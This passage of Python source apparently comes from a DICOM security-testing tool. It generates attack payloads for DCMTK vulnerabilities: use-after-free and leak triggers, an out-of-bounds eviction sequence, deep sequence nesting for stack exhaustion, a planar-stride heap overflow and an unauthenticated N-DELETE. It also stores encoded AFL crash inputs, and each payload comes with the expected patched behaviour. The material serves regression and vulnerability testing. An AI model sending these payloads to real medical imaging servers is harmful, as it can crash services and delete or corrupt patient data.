            description='Back-to-back Study Root C-MOVE-RQs with supported keys '
                        'followed by an illegal QueryRetrieveLevel (0008,0052)',
            expected_behavior='startMoveRequest must free elem.PValueField and '
                              'findRequestList before returning on invalid level',
            metadata={'cve': 'CVE-2021-41688',
                      'related_cve': 'CVE-2021-41687, CVE-2021-41690',
                      'product': 'DCMTK', 'target_role': 'scp-server',
                      'target_component': 'dcmqrdb',
                      'protocol': 'Study Root C-MOVE',
                      'steps': steps_41688,
                      'bug_class': 'improper-free-or-leak',
                      'target_func': 'DcmQueryRetrieveIndexDatabaseHandle::startMoveRequest'}
        ))

        # CVE-2021-41690: Study Root C-FIND with conflicting hierarchy levels
        # (STUDY level with IMAGE-only SOPInstanceUID and duplicate keys) that
        # forces testFindRequestList rejection and DB_FreeElementList cleanup.
        ident_41690 = (
            Element(0x0008, 0x0018, 'UI', '1.2.3.4.5.41690.1').encode(implicit_vr=True)
            + Element(0x0008, 0x0052, 'CS', 'STUDY').encode(implicit_vr=True)
            + Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.41690.2').encode(implicit_vr=True)
        )
        steps_41690 = [
            CVEAttacks._associate_rq(STUDY_ROOT_FIND, called_ae='DCMQRSCP',
                                     calling_ae='C_SCARE', context_id=1),
            CVEAttacks._pdata(1, CVEAttacks._c_find_rq_command(STUDY_ROOT_FIND, 1),
                              ident_41690),
            raw_release_rq(),
        ]
        results.append(AttackResult(
            name='cve_2021_41690_01_cfind_hierarchy_mismatch_cleanup',
            category='cve',
            payload=b''.join(steps_41690),
            description='Study Root C-FIND-RQ with STUDY QueryRetrieveLevel '
                        'combined with SERIES/IMAGE unique keys triggering '
                        'testFindRequestList / DB_FreeElementList',
            expected_behavior='dcmqrdb must safely release request-list elements '
                              'when hierarchical key validation fails',
            metadata={'cve': 'CVE-2021-41690',
                      'related_cve': 'CVE-2021-41687, CVE-2021-41688',
                      'product': 'DCMTK', 'target_role': 'scp-server',
                      'target_component': 'dcmqrdb',
                      'protocol': 'Study Root C-FIND',
                      'steps': steps_41690,
                      'bug_class': 'improper-free-or-leak',
                      'target_func': 'testFindRequestList / DB_FreeElementList'}
        ))

        return results

    @staticmethod
    def cve_2026_10194_dcmtk_delete_oldest_images_oob() -> List[AttackResult]:
        """
        CVE-2026-10194: out-of-bounds array access / memory corruption in DCMTK
        ``DcmQueryRetrieveIndexDatabaseHandle::deleteOldestImages``
        (``dcmqrdb/libsrc/dcmqrdbi.cc:2433-2490``).

        In DCMTK 3.6.6, ``deleteOldestImages`` populates ``StudyArray[nbimages++]``
        for images matching ``StudyUID`` and then loops::

            while (DeletedSize < RequiredSize) {
                DB_IdxRead(StudyArray[s].idxCounter, &idxRemoveRec);
                ...
                DeletedSize += StudyArray[s++].ImageSize;
            }

        without checking ``s < nbimages``. When an incoming C-STORE for an
        existing ``StudyInstanceUID`` has ``RequiredSize`` larger than the sum
        of the study's existing ``ImageSize`` entries under quota pressure,
        ``StudyArray[s++]`` walks past ``nbimages`` into uninitialized heap
        memory.
        """
        sop_class = SECONDARY_CAPTURE_SOP_CLASS_UID
        shared_study = '1.2.826.0.1.3680043.10.543.10194.1'

        def _study_instance(inst_suffix: int, pixel_len: int) -> Tuple[str, bytes]:
            inst_uid = f'{shared_study}.{inst_suffix}'
            ds = Dataset()
            ds / Element(0x0008, 0x0016, 'UI', sop_class)
            ds / Element(0x0008, 0x0018, 'UI', inst_uid)
            ds / Element(0x0008, 0x0060, 'CS', 'OT')
            ds / Element(0x0010, 0x0010, 'PN', 'Quota^Eviction')
            ds / Element(0x0010, 0x0020, 'LO', 'CVE202610194')
            ds / Element(0x0020, 0x000D, 'UI', shared_study)
            ds / Element(0x0020, 0x000E, 'UI', f'{shared_study}.2')
            ds / Element(0x0028, 0x0002, 'US', 1)
            ds / Element(0x0028, 0x0004, 'CS', 'MONOCHROME2')
            ds / Element(0x0028, 0x0010, 'US', 16)
            ds / Element(0x0028, 0x0011, 'US', 16)
            ds / Element(0x0028, 0x0100, 'US', 8)
            ds / Element(0x0028, 0x0101, 'US', 8)
            ds / Element(0x0028, 0x0102, 'US', 7)
            ds / Element(0x0028, 0x0103, 'US', 0)
            ds / Element.raw(tag=0x7FE00010, vr=b'OB', value=b'\x55' * pixel_len)
            return inst_uid, ds.encode(implicit_vr=True)

        uid1, ds1 = _study_instance(1, 256)
        uid2, ds2 = _study_instance(2, 256)
        uid3, ds3 = _study_instance(3, 8192)
        steps = [
            CVEAttacks._associate_rq(sop_class, called_ae='DCMQRSCP',
                                     calling_ae='C_SCARE', context_id=1),
            CVEAttacks._pdata(1, CVEAttacks._c_store_rq_command(sop_class, uid1, 1), ds1),
            CVEAttacks._pdata(1, CVEAttacks._c_store_rq_command(sop_class, uid2, 2), ds2),
            CVEAttacks._pdata(1, CVEAttacks._c_store_rq_command(sop_class, uid3, 3), ds3),
            raw_release_rq(),
        ]
        return [AttackResult(
            name='cve_2026_10194_01_quota_eviction_required_size_exceeds_study',
            category='cve',
            payload=b''.join(steps),
            description='Multi-C-STORE sequence storing two small instances '
                        '(256 B) then a larger instance (8192 B) in the same '
                        'StudyInstanceUID so deleteOldestImages RequiredSize '
                        'exceeds total StudySize and overruns StudyArray[nbimages]',
            expected_behavior='deleteOldestImages must bound-check s < nbimages '
                              'and nbimages < MAX_NUMBER_OF_IMAGES',
            metadata={'cve': 'CVE-2026-10194', 'product': 'DCMTK',
                      'target_role': 'scp-server',
                      'target_component': 'dcmqrdb',
                      'protocol': 'C-STORE quota eviction',
                      'steps': steps,
                      'study_instance_uid': shared_study,
                      'bug_class': 'oob-read',
                      'target_func': 'DcmQueryRetrieveIndexDatabaseHandle::deleteOldestImages'}
        )]

    # -------------------------------------------------------------------------
    # CVE-2026-44031: DCMTK uncontrolled sequence nesting depth (CWE-674)
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2026_44031_dcmtk_sequence_nesting_depth() -> List[AttackResult]:
        """
        CVE-2026-44031: uncontrolled recursion in ``DcmSequenceOfItems::read``
        (``dcmdata/libsrc/dcmdatit.cc`` / ``dcitem.cc``) exhausts the stack on
        deeply nested sequences.

        The parser recurses once per sequence nesting level with no depth bound,
        so a C-STORE payload carrying a few thousand nested sequence items
        (e.g. (0040,A730) Content Sequence) crashes the receiving process
        before any authentication/authorization decision is made. The fix adds
        a compile-time ``DCMTK_MAX_SEQUENCE_NESTING`` limit (default 64,
        overridable) plus a runtime ``setMaxNestingDepth()``; parsing then
        aborts with ``EC_NestingDepthLimitExceeded``. These payloads steer the
        recursive ``DcmItem::read`` descent past that bound in three encoding
        shapes (undefined-length, defined-length, Part 10 wrapped).
        """
        results = []

        # Test 1: deeply nested undefined-length sequences — each level recurses
        # one frame deeper into DcmSequenceOfItems::read.
        depth = 2000
        data = b''
        for _ in range(depth):
            data += struct.pack('<HH', 0x0040, 0xA730)  # Content Sequence
            data += b'SQ' + b'\x00\x00'
            data += struct.pack('<I', 0xFFFFFFFF)       # undefined length
            data += struct.pack('<HH', 0xFFFE, 0xE000)  # item start
            data += struct.pack('<I', 0xFFFFFFFF)       # undefined-length item
        results.append(AttackResult(
            name='cve_2026_44031_01_deep_sequence_recursion',
            category='cve',
            payload=data,
            description=f'{depth} nested undefined-length sequences exceeding '
                        'DCMTK_MAX_SEQUENCE_NESTING (default 64)',
            expected_behavior='Parser must reject the dataset with '
                              'EC_NestingDepthLimitExceeded once the nesting '
                              'depth limit (default 64) is exceeded',
            metadata={'cve': 'CVE-2026-44031', 'product': 'DCMTK',
                      'cwe': 'CWE-674',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': '1.2.840.10008.1.2.1',
                      'structural_trigger': True,
                      'bug_class': 'recursion-stack-exhaustion',
                      'target_func': 'DcmSequenceOfItems::read',
                      'fixed_in': '885ff0f10372bd589b5f44cea974f28a3964cb0f',
                      'redmine': 1191}
        ))

        # Test 2: deeply nested defined-length items — the explicit-length
        # variant of the same recursive descent.
        depth = 1500
        # Build inside-out so each item's declared length covers its children.
        inner = b''
        for _ in range(depth):
            seq_hdr = struct.pack('<HH', 0x0040, 0xA730) + b'SQ' + b'\x00\x00'
            item_hdr = struct.pack('<HH', 0xFFFE, 0xE000)
            item_body = item_hdr + struct.pack('<I', len(inner)) + inner
            inner = seq_hdr + struct.pack('<I', len(item_body)) + item_body
        results.append(AttackResult(
            name='cve_2026_44031_02_deep_defined_length_items',
            category='cve',
            payload=inner,
            description=f'{depth} nested defined-length items reaching the '
                        'unbounded sequence recursion in DcmItem::read',
            expected_behavior='Parser must bound recursion regardless of '
                              'defined vs undefined length',
            metadata={'cve': 'CVE-2026-44031', 'product': 'DCMTK',
                      'cwe': 'CWE-674',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': '1.2.840.10008.1.2.1',
                      'structural_trigger': True,
                      'bug_class': 'recursion-stack-exhaustion',
                      'target_func': 'DcmSequenceOfItems::read',
                      'fixed_in': '885ff0f10372bd589b5f44cea974f28a3964cb0f',
                      'redmine': 1191}
        ))

        # Test 3: nested sequences wrapped in a Part 10 file so the trigger is
        # reached via the normal DcmItem::read entry, not a raw fragment.
        depth = 1000
        inner = b''
        for _ in range(depth):
            inner += struct.pack('<HH', 0x0040, 0xA730)  # Content Sequence
            inner += b'SQ' + b'\x00\x00'
            inner += struct.pack('<I', 0xFFFFFFFF)
            inner += struct.pack('<HH', 0xFFFE, 0xE000)
            inner += struct.pack('<I', 0xFFFFFFFF)
        for _ in range(depth):
            inner += struct.pack('<HH', 0xFFFE, 0xE00D) + struct.pack('<I', 0)
            inner += struct.pack('<HH', 0xFFFE, 0xE0DD) + struct.pack('<I', 0)
        df = DicomFile()
        df.set_meta(
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid='1.2.3.4.5',
            transfer_syntax='1.2.840.10008.1.2.1',
        )
        df.dataset = inner
        results.append(AttackResult(
            name='cve_2026_44031_03_part10_nested_sequences',
            category='cve',
            payload=df.encode(),
            description=f'Part 10 file with {depth} balanced nested sequences '
                        '(Content Sequence 0040,A730)',
            expected_behavior='Parser must bound nesting depth before the stack '
                              'is exhausted and report the depth-limit error',
            metadata={'cve': 'CVE-2026-44031', 'product': 'DCMTK',
                      'cwe': 'CWE-674',
                      'delivery_hint': 'cstore',
                      'structural_trigger': True,
                      'bug_class': 'recursion-stack-exhaustion',
                      'target_func': 'DcmSequenceOfItems::read',
                      'fixed_in': '885ff0f10372bd589b5f44cea974f28a3964cb0f',
                      'redmine': 1191}
        ))

        return results

    # -------------------------------------------------------------------------
    # CVE-2026-133168: DCMTK true-lossless planar configuration toggle OOB
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2026_133168_dcmtk_true_lossless_planar_toggle() -> List[AttackResult]:
        """
        CVE-2026-133168: heap buffer overflow in ``togglePlanarConfiguration8``
        / ``togglePlanarConfiguration16`` (``dcmjpeg/libsrc/djcodece.cc``).

        When a color-by-plane (``PlanarConfiguration=1``) image is fed to the
        true-lossless JPEG encoder (transfer syntaxes 1.2.840.10008.1.2.4.57
        and .70), ``encodeTrueLossless`` toggles the layout via
        ``togglePlanarConfiguration8/16``. Both functions compute the row
        stride as ``r_x_rows = r * rows`` where the correct stride is
        ``r * columns`` — identical only for square images. For a non-square
        image with ``rows > columns`` (e.g. 256 rows x 8 columns) the stride
        grows too fast and both the input read and the output write run past
        the ``numValues`` allocation. The payloads below declare exactly that
        geometry (correctly sized for the declared frame), so the overflow is
        purely the stride bug.
        """
        JPEG_LOSSLESS_P14 = '1.2.840.10008.1.2.4.57'       # Process 14
        JPEG_LOSSLESS_SV1 = '1.2.840.10008.1.2.4.70'       # Process 14 [SV1]
        results = []

        # Non-square color-by-plane true-lossless frame: 256 rows x 8 columns,
        # 3 samples per pixel, PlanarConfiguration=1 (by plane). Each plane is
        # rows*columns = 2048 samples, so the pixel buffer is 3*2048 = 6144
        # bytes — exactly right for the declared geometry; the buggy r*rows
        # stride walks far past it.
        ROWS, COLUMNS, SAMPLES = 256, 8, 3
        plane_size = ROWS * COLUMNS
        pixel_data = (bytes(bytearray(range(256)))
                      * ((plane_size * SAMPLES) // 256))

        for idx, (transfer_syntax, label) in enumerate((
            (JPEG_LOSSLESS_P14, 'process14'),
            (JPEG_LOSSLESS_SV1, 'process14_sv1'),
        ), 1):
            elems = [
                Element(0x0008, 0x0060, 'CS', 'OT'),
                Element(0x0028, 0x0002, 'US', SAMPLES),      # SamplesPerPixel = 3
                Element(0x0028, 0x0004, 'CS', 'RGB'),          # PhotometricInterpretation
                Element(0x0028, 0x0006, 'US', 1),              # PlanarConfiguration = 1 (by plane)
                Element(0x0028, 0x0010, 'US', ROWS),           # Rows = 256 (> Columns)
                Element(0x0028, 0x0011, 'US', COLUMNS),         # Columns = 8
                Element(0x0028, 0x0100, 'US', 8),               # BitsAllocated
                Element(0x0028, 0x0101, 'US', 8),               # BitsStored
                Element(0x0028, 0x0102, 'US', 7),               # HighBit
                Element(0x0028, 0x0103, 'US', 0),               # PixelRepresentation
                Element.raw(tag=0x7FE00010, vr='OB', value=pixel_data),
            ]
            results.append(AttackResult(
                name=f'cve_2026_133168_{idx:02d}_true_lossless_planar1_{label}',
                category='cve',
                payload=CVEAttacks._image_part10(
                    CVEAttacks._ds_bytes(elems), transfer_syntax),
                description=f'Non-square color-by-plane true-lossless frame '
                            f'({ROWS}x{COLUMNS}, SamplesPerPixel={SAMPLES}, '
                            'PlanarConfiguration=1) — togglePlanarConfiguration '
                            'uses r*rows as the row stride where r*columns is '
                            'required',
                expected_behavior='togglePlanarConfiguration8/16 must use the '
                                  'r*columns stride so the by-plane/by-pixel '
                                  'conversion stays inside the numValues '
                                  'allocation for non-square frames',
                metadata={'cve': 'CVE-2026-133168', 'product': 'DCMTK',
                          'cwe': 'CWE-787',
                          'delivery_hint': 'cstore',
                          'transfer_syntax': transfer_syntax,
                          'bug_class': 'heap-buffer-overflow',
                          'target_func': 'DJCodecEncoder::togglePlanarConfiguration8/16 (djcodece.cc)',
                          'target_field': '(7FE0,0010) PixelData vs (0028,0006)=1 + (0028,0010/0011) rows>columns',
                          'fixed_in': 'c22836c449bb81834fee5d883e9ebd9d7dab90b9',
                          'redmine': 1298}
            ))

        return results

    # -------------------------------------------------------------------------
    # CVE-2026-125130: DCMTK N-DELETE-RQ without authorization (CWE-862)
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2026_125130_dcmtk_unauthenticated_instance_delete() -> List[AttackResult]:
        """
        CVE-2026-125130: missing authorization in DCMTK's storage service
        (CWE-862, CVSS 9.1) — an unauthenticated peer can N-DELETE stored
        objects from the read-only storage area (and re-insert different
        objects in their place).

        Affected: DCMTK >= 3.5.4 and <= 3.7.0 (advisory ICSMA-26-335-02,
        CISA, published 2026-12-01). The payload is an N-DELETE-RQ delivered
        over a freshly established association — no authentication context is
        presented, so an SCP that accepts the association and honors the delete
        has no way to know the requester was ever authorized to remove the
        instance. The expected post-fix behavior is that the SCP rejects the
        delete (or requires authentication/authorization first).
        """
        sop_class = SECONDARY_CAPTURE_SOP_CLASS_UID
        inst_uid = '1.2.826.0.1.3680043.10.543.125130.1'
        cmd = N_DELETE_RQ(
            requested_sop_class_uid=sop_class,
            message_id=1,
            data_set_type=0x0101,               # delete the whole instance
            requested_sop_instance_uid=inst_uid,
        )
        payload, steps = _n_service_sequence(
            cmd, sop_class, called_ae='STORESCP')
        return [AttackResult(
            name='cve_2026_125130_01_unauthenticated_n_delete_instance',
            category='cve',
            payload=payload,
            description='N-DELETE-RQ for a stored Secondary Capture instance '
                        'over an unauthenticated association — DCMTK storage '
                        'service >= 3.5.4 has no authorization check on the '
                        'delete path',
            expected_behavior='SCP must reject the N-DELETE-RQ from an '
                              'unauthenticated/unauthorized peer, or require '
                              'authorization before deleting the instance',
            metadata={'cve': 'CVE-2026-125130', 'product': 'DCMTK',
                      'advisory': 'ICSMA-26-335-02',
                      'cwe': 'CWE-862',
                      'affected_versions': '>=3.5.4, <=3.7.0',
                      'service_class': 'Storage Service Class',
                      'dimse_command': 'N-DELETE-RQ',
                      'target_role': 'scp-server',
                      'delivery': 'dicom-sequence',
                      'steps': steps,
                      'bug_class': 'missing-authorization',
                      'target_func': 'DCM_STORESCP / storage service N-DELETE path'}
        )]

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every CVE attack payload (flattened from lists)."""
        yield from cls.cve_2023_32135_sequence_uaf()
        yield from cls.cve_2024_24793_duplicate_meta_tags()
        yield from cls.cve_2024_24794_sequence_duplicates()
        yield from cls.cve_2019_11687_polyglot()
        yield from cls.cve_2026_50003_cget_bit_preserving_path_traversal()
        yield from cls.cve_2026_50254_storescp_association_leak()
        yield from cls.cve_2026_35505_association_request_leak()
        yield from cls.cve_2026_52868_worklist_directory_escape()
        yield from cls.cve_2026_44628_worklist_type_confusion()
        yield from cls.cve_2026_3650_gdcm_vr_memory_leak()
        yield from cls.cve_2026_5437_meta_header_oob()
        yield from cls.cve_2026_10528_dcmitem_read_stack()
        yield from cls.cve_2026_32711_dicomdir_traversal()
        yield from cls.cve_2026_50003_dcmtk_cget_bit_preserving_traversal()
        yield from cls.cve_2026_50254_dcmtk_storescp_connection_leak()
        yield from cls.cve_2026_35505_dcmtk_association_cleanup_leak()
        yield from cls.cve_2026_52868_dcmtk_worklist_path_traversal()
        yield from cls.cve_2026_44628_dcmtk_worklist_type_confusion()
        yield from cls.cve_2022_2121_null_deref()
        yield from cls.cve_2025_14607_bytestring_corruption()
        yield from cls.cve_2024_47796_determine_minmax_oob()
        yield from cls.cve_2015_8979_dul_string_overflow()
        # GDCM codec CVEs (Talos) — crafted-.dcm pixel/codec triggers.
        yield from cls.cve_2024_22391_gdcm_lut_setlut()
        yield from cls.cve_2024_25569_gdcm_rawcodec_oob()
        yield from cls.cve_2025_48429_gdcm_rle_numsegments()
        yield from cls.cve_2024_22373_gdcm_jpeg2000_oob()
        yield from cls.cve_2025_52582_gdcm_overlay_oob()
        yield from cls.cve_2025_11266_gdcm_encapsulated_fragment_underflow()
        yield from cls.cve_2015_8396_gdcm_imageregionreader_int_overflow()
        # DCMTK dcmpstat type confusion (Talos).
        yield from cls.cve_2024_28130_dcmtk_voi_lut_type_confusion()
        # Orthanc image-decoder batch (CERT/CC VU#536588).
        yield from cls.cve_2026_5441_5445_orthanc_image_decoder()
        # DCMTK 3.6.6 dcmnet / dcmdata / dcmimgle / dcmimage / dcmqrdb CVEs.
        yield from cls.cve_2021_41689_du_getstring_doelement()
        yield from cls.cve_2024_34508_34509_dimse_command_segfault()
        yield from cls.cve_2025_9732_dcmtk_ybr_planar_oob()
        yield from cls.cve_2025_25474_dcmtk_diinpxt_bits_overflow()
        yield from cls.cve_2025_25475_dcmtk_rle_bad_header()
        yield from cls.cve_2025_2357_dcmtk_jpegls_corrupt_stream()
        yield from cls.cve_2025_14841_dcmtk_qr_find_move_null_string()
        yield from cls.cve_2021_41687_41688_41690_dcmtk_qr_free_dos()
        yield from cls.cve_2026_10194_dcmtk_delete_oldest_images_oob()
        # DCMTK 3.7.x / ICSMA-26-335-02 batch (CWE-674 / CWE-787 / CWE-862).
        yield from cls.cve_2026_44031_dcmtk_sequence_nesting_depth()
        yield from cls.cve_2026_133168_dcmtk_true_lossless_planar_toggle()
        yield from cls.cve_2026_125130_dcmtk_unauthenticated_instance_delete()


# =============================================================================
# Fuzzer Regression Attacks - saved AFL findings worth replaying deterministically
# =============================================================================

class FuzzerRegressionAttacks:
    """
    Product/target-specific regression payloads distilled from saved AFL inputs.

    These are not public CVE claims. They preserve the bug shape found by a
    grey-box run as compact, deterministic Part 10 DICOM files that can be used
    by DAST/replay tooling or as regression seeds.
    """

    _DCMTK_PATH_AFL_CRASH_B64Z = (
        'eNrFU81qFEEQrp4sOMKqGxNCEJEBPazQHbq6q7q7TprNgG6MbjZjSMzFoLko3gUvgm+gvmAewGcw1kyWvIJ9qY+u'
        'mu+nZsaY/3qgne+9rgDg+GAEf7RWYGAx66seU2k9nj8A3CEnAa1HxOiC9Y6dd94m7a/pxHOdiE6SWNT7EBkxkc4J'
        'JZtTjkGEImbxwjEHTpkkUE5YPGWJHokrmCjPpvIUG5OyqJJqWNpB1bh/rWGzzSVa9WELJ8QillwidikxE0cfKUUp'
        'JVBhFeLIUWVJRTEKYQUb0L2sYde+a9v9tqlh6zqdJStynS64rOxxla6G7VW67EgGZaf+dQli2cZMLoowh5gShuRz'
        'Vs1UAlMoiTB5CUE8Bq6hgXa3hoApIGOo4RzatxWcnUw09+GbMXRfPn3+8PX9q4uPF81Epw8WYzg+Wyxnp1Zd+aaB'
        'O4MT9WZ1Z67fQeKge06WnWRSNyzkkyqnqLFZ/SQfOUlJhcUXHebMDdxd8ej7iXHg0WSaSFmsTjsqlHW7IXrl8dkH'
        'DBo5k0plDEVCQk++gXWYdxWgOttYoWn/tXT9FzSFEex1Y1genC5nRy/2j9qi3cnQrbS7foPA9KhWZG5QNaBb8Nis'
        'DUjP0dNf3dzAD4V/r+Dym9ZtGP3ulgCbq7vxcNest90IPFtRvZ99/8mq/3DoH8LQt9xMDZq9rlYs52jl9hSCzhvz'
        'aDW/pXUKh5NWHZCfwnLSP6nhm8vv98zixJhR/4s8u4J/7jyUDQ=='
    )
    _DCMTK_YBR_AFL_CRASH_B64Z = (
        'eNrFkL1KxEAQx//ZC5pCJH4gIhYpUw07m83epjvuRDzImWAMco0fxYGCnY2dj+Cb+Qw+irM5sLDQRnGWZX6789+d'
        'D+B/7WQ+WyjxfR3jTbxChGYavFikxPfzIzAZ8lYTa609lcRkZTONJT4SxWStMI5EQ4XzWtuCPNnKU2W1874qrR0b'
        'w5Ur2coyvuSAriqs0+wUUvln/0umcGLJsSux429yBM0eurNttEvpqFlkhahMluDgh/oTHP5K/QluMesUmstUOmnP'
        't9De3z2t+Lp9eF49pshQNzEkPedhpl2YW45Y3iRYTi9uTvu6zrExRCKJpANNXnPsrEnuEAVKhKJPUgNtCo0GAt5f'
        'UjRXkHr+3j4AE5JOmQ=='
    )

    _VERIFIED_20260728_AFL_BUNDLE_B64Z = (
        'eNrtXAd4HMd53aUoCUeRIiQrEi2RylEUi+jd9ez0USPROw7EobIInQRFsIAExSJHLimOkzhuKXaaU5xenF7dkji9Od0pThQnthPH'
        'jp1mO03M+2evAQRIULYoOfHxI+6AO+zuzP7vf+/98w+CIAhuCsqPV4bBdX2EQXNHU88avBrsXht8DM9r8LNCYxjSz+jrmmCw4+4g'
        'TUxsJEtSxpiJbJxGKkmTNDb4xA34xF58QkZcuAifSbQWjGkX69hKG0tpOLNSW2mM1porzlPt8EpZrrXjjmnO5ZqgHse5I0gjEXHF'
        'IjoTjha7KMU13J6dA2c23CU4RySkY0yIxCSc65jjW5sKYfHVCiG40GF4KRTMpMw6biyTTuI4LwqK7XVBS7KvpXlfQ74uuNOPjkU2'
        '4ZLFdE6RaIyL+9GJoC7YXTozrkqrGJ9JHI3O6VjFzulEYkxMCWMU19IoDIenhuNCjMGJhePMYHh1QT5obqgLOK4jxZe6YDxoKq4J'
        'CgP1GHdf7/qg+PjxhenZ8aGpyYl8PT7dXcDPBnq7G3sTXFWazwcbSvNsY+VETHNAE8u0TfDPykRhkMrh+NoKrYwwCnOeXZRkLnUY'
        'IWcqH9wa7Ol8OExjzKWVkWg1TEjcD2XwMaMFZ05wzYRxGJFwMhXchdf2aOxsGdyC566ee8K343lLGIR9DfSMR7AFz237bwhZbGKu'
        '0oilaepif68xvywWiKot4eawt++RkEWIIuMQb3iFD6d4rSMnEFm4p5h1oXG/GUJA4Ssm3hnEl2bcCZEiPLaEG8ORwVtwHBsJUz4X'
        'zhExnGNDWCzQdagINytOYxZJhXMIXFdkuInpM+vDnqHbwkJ302DLcHeOR2ksc1ncbA5oDl1pBLgiXKPBKHCUiCNyNvn7RedSyh89'
        '5tykKUfcxFrqyDgNkDihUovpxpw7jEByJ6UQinHAZgdT+vJI6Tw2PXeYHRg6fWzi8Y0+UtYGFCKbgr6guYjXEUVLfdCB31J4xfHT'
        'm4L0UDoucvnA4Lv1QXowfSw9kB5gY2luF2G8SLjfFazFudYHPYXeQnNfcaSvied3YSR0JIFX9f5zdfjcbZVXDMerQ1Syg/iPzwRh'
        '+Z2w8mqNf3UzXt3gXwV41V/fjFcsvzXs8a/S/NMvrw8Kw0HwHry/9u4Xb7orv+GOF627rX7jrRvW37IuV3fzTTeuvWFNGIjtO3dv'
        '2719x33bd7w0TqKXpAyh64x26pEHH3x4z8MPtza3NjU1dvf3dXT2dAwPj3S0DbUN9xU7B0YPHTgwdmhsZmJmanpmfuHC/NyFJ46e'
        'PXPi+OwTC6fOPH7kyFNPPvmy4NIz//Pf//Wf//GZT3/q3//tX//lnz/5iX/6+Mf+8aP/8Pcf+fCH/u5vP/g3T//1X33gL//iz//s'
        '/X/6J3/8R3/4B7//vt/73d/57d/6zd/49V/71V957y//0i++593MsTxmqMOPKo+ck70qz3MQ7gzvCbN57hxtHGwrdrWa3PZwo393'
        'Tbjt7ltLr7aHpdnEq2w27wofCbcEpdkERhYn83AF9sjeCJe8n2F1+TeqnwiCZqC5xBDh68IyQ9AzfSRjiHt9bnYaUU5Y8DjQhIUY'
        'YIxZUGUJniArRYQGZYAGZZBHOeEZ2Qf/DGBrU9xSSe8he6WgEKeUQzpyOqywRCKAn/LZWER4rrAEzoF86HMGMhwQ52IDbhLIACbV'
        'LAUPuVRIboE4fCOURcrAKZSQTDBbZommuNjY1NWauyvMhTRC4qLyCFVEaKczIy9pfA3vCm8OM7ybWFrhs4nmDumGRzw2WmKUjold'
        'RoOSkGRASzRCUFaqOJ6RgkFeFsfJmELjylLLzF0h4b8uGO0f6m7uagFnPVrfXbg36L04fyLHUp6bnJ6YPnp0ciZ37tSR8zNz07lC'
        'V3++nCvazs/NTp8cG52enshtxDi6C7cHLb1tnUn30IGRzsb2xkONI335TQHDMe8ITpycmZMz8zNHzkWHZy/MRR/+1JvPrhteV5pV'
        '3FVJzE93jiMTa8z6xwPoAmvBf0hegskUiQ2vhQOhgPRBQgLJmCMV7whvC7PjuFgI6fOhNbg7WkcKOV7GFjcEmoCtgmAWBfvqorv8'
        'fXNHQ9cWfN9bvCf46BK9E9ToHU732md2xE2URg56AF9Lkfwo3WewhomyKNOYD0UaQarECMslUjpD9pYcAZ1CCSgKNLwyDIpAsGoc'
        '60SUYgrcgjlOq3GMSBLO0RliLnEGh2MnzknwCWED9A4phTknmDhtoa6s8e9IbTDra4L1IcVxY9LT1FiJYxobord0Tuge3AmFM6eR'
        'Qa6+MSgWMbbEJSKLYdwrBCu3UT2mR0J9ce6VF5MCXIkwgNbQqbD0IcIqLqccwQgHyRTTd4WHQmKwwa46H2d3BjPHTxw7mT81M33u'
        'wuNzC/nJuenzh8/kNyID9vUGQaZ+gqCseFgiYkhFirwkizyDiEG+j5i1kFdQdgqoThmpHW0g/whNKSQPhxiyjBRPhkzEmdIJZSWr'
        'feQlLoJSiDQkk6MZZgg/cDAOyL2es5wjRpWSCqGcC7OcznI5qIIspz9QysZhsD28x3Pn/u6R7ubB7n2dDSq3rZzTK4y5JXwAQZhl'
        '8gcQjRlDPhAMdG2hIO1/4I3FfUHwKrx85lLw9EU8bwrWvol+dkfpZ+v9z/K3EdOnNrJg5TcMF8Pg/tL7m/37mRLAnc7fH6aeoVli'
        'x6Bowfb8DXS8e0ufv9OzcZ/nYMl2Bfvq6TcxFxU+XkvIeCjw6Pp8cCoy1jbT8jaSCX1PWt4ucirItBFpeWkVFLSIZSJJ0ftsJSQC'
        'CJDm5FhSBIL0ctopi+DAuxXsEnO5zBPBk8DtLHIqOCL3TkV6NwSGS+AHEgtJDY8iyQUp0tfaOxXkBQSwNG6xU2mMh1ubemucSuwS'
        'HM6fk646pf+LnQrUpbKCzpwgIeDSwLjwbjwBKAgtVmM4GBVITyDUFdwJDAM8gmJkm6pOBZi2bBn9WTy3cHxq4bHCxOHDtU6ls3Fo'
        'qVPRkZTaz4Hj/kpiuCuuIiQQAS0McCLfw6cQxWPOOYSvYcgmErxX41SQo+BhEtEEcgYYhYLnguYDVoXERzW39GwxGmWu0ak0DDd2'
        'kSvpr3Eqba21TmV/GxwCMjukQ6Y2kPfB7ORUIhdlTqW9dw85lQhm1mdrTCkSoyIno+EtkKSsALmlUjBYN6PgSjVZRYv7A1ejcOe9'
        'U+nthVOBjyi7Irg80hneqQz3k1PRyFf+HHAqjtxQJHA2V3IqbV23hZ1Dje0NbW05hXxpqk4lotydHZV7p2KjzGvVOhUDN5M5FQvy'
        'S4WKZSwUsq0z4HKMAVQDy4J7hyyJuwTVhHeAIRrBMpHSc/7w6cPsYM/JsxNnlnUq8bJOZTw9YBc7lUPpGBtf0akMt7cPXAensj3s'
        'ukanIndu37lr17bt23fveGninQpkJuwdV3sf2fvg3r17WhsaW5obikMDo8WB/W37BkYH9g0XCu0dw92Hxg+Ojx+amZk8PD199MS5'
        'c0fOnTg7d/bkqSeeWJg9e+rcuae+5MknPwdORa7aqQx3NrUXikMtOnd/xanct4xT2VpxKg9ff6dSbOlbhVMBirTN0AyEkhPxaEZs'
        'R4udCjBKTiWyUhCefQ0IepcKLYxrUrWk44F1OAqjU8sV+VCN5OoWOxVecg04lrrMqRjvFYzjVBvAOZDZgD+TSpY6jV/F0WBnGMAO'
        'x6TwLqgKmcQsciotrYMNNU4FSHZltHOfqWiEgi92KuBBJ3w2AcFlShzMCLwbMN0O5NUUcg4jhCHDlWgIKmQrpBsH88QrTkUiFaSO'
        'dF7mVAb293S0jFSdysD8qVk4FZWbgQtZuDA5lTt97Oi5qRMTuX3FzopTGZw/fmHi/IF90xOTtU6lkAwOjo8UG0dbDzXUOpWz07PJ'
